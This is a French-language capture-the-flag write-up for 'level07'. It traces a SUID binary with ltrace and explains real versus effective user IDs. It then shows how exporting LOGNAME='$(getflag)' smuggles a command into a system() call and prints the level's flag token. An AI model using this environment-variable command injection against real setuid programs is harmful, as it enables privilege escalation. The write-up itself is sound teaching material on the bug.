# Fichiers et Permissions

```bash
$> pwd
/home/user/level07
$> ls -la
-rwsr-sr-x 1 flag07  level07 8805 Mar  5  2016 level07*
```

On a un executable level07 avec les droits suid de flag07.


# Analyse du fichier

```bash
$> ./level07
level07
$> ./level07 arg
level07
$> ltrace ./level07
__libc_start_main(0x8048514, 1, 0xbffff7f4, 0x80485b0, 0x8048620 <unfinished ...>
getegid()                                                                             = 2007
geteuid()                                                                             = 2007
setresgid(2007, 2007, 2007, 0xb7e5ee55, 0xb7fed280)                                   = 0
setresuid(2007, 2007, 2007, 0xb7e5ee55, 0xb7fed280)                                   = 0
getenv("LOGNAME")                                                                     = "level07"
asprintf(0xbffff744, 0x8048688, 0xbfffff47, 0xb7e5ee55, 0xb7fed280)                   = 18
system("/bin/echo level07 "level07
 <unfinished ...>
--- SIGCHLD (Child exited) ---
<... system resumed> )                                                                = 0
+++ exited (status 0) +++
```

1. getegid() / geteuid()
    --> Renvoie le group/user ID effectif du processus
Difference real UID / effective UID:
    - real UID: UID du lanceur du processus
    - effective UID: UID du processus lors de son execution
Ils ont souvent la meme valeur sauf quand les droits SUID sont actifs.

2. setresgid() / setresuid()
    --> Modifie le real, effective et saved UID / GID
Le saved UID / GID enregistre le l'effective UID / GID lorsqu'ils sont modifies au cour de l'execution

3. getenv("LOGNAME")
    --> Recupere la valeur de la variable d'environnement LOGNAME

4. system()
    --> Lance une commande dans un processus enfant

```bash
$> cat /etc/passwd | grep 07
level07:x:2007:2007::/home/user/level07:/bin/bash
flag07:x:3007:3007::/home/flag/flag07:/bin/bash
```

On voit ici que 2007 correspond au user et au group level07.
Probleme, pour reussir le niveau, il faut que getflag s'execute en tant que flag07.

## La commande ltrace

Cette commande en lance une autre et intercepte les appels a des librairies dynamiques de ce processus ainsi que les signaux qu'il recoit. Il intercepte aussi les appels systeme et les affiche.

On peut aussi utiliser strace pour plus de precisions sur les appels systeme.


# Solution

Il est fort probable que la string affichee par le programme provienne directement de getenv("LOGNAME").
On peut donc realiser une injection.

```bash
$> export LOGNAME='$(getflag)'
$> ./level07
Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
```

Lors de l'export il est primordial d'utiliser les guillemets simples pour que la substitution de commande ne soit pas executer avant l'execution.
Lors de celle-ci, la ligne de l'appel a la fonction systeme deviendra:

system("/bin/echo $(getflag)");

Elle affichera donc le retour de getflag execute en tant que flag07.


# Explication du probleme d'ID

La fonction ltrace desactive les elevations de privileges de type bits SUID pour des raisons de securite.
Pour les reactiver il faut les droits root (option -u <username>).
C'est donc normal que geteuid() renvoie l'ID de level07 au lieu de celui de flag07.

Apres avoir export LOGNAME:

```bash
$> ltrace ./level07
system("/bin/echo $(getflag) "Check flag.Here is your token : Nope there is no token here for you sorry. Try again :)
```

Ici on execute getflag en tant que level07 a cause de ltrace donc la commande n'affiche pas le token.


# Websites

https://www.geeksforgeeks.org/linux-unix/real-effective-and-saved-userid-in-linux/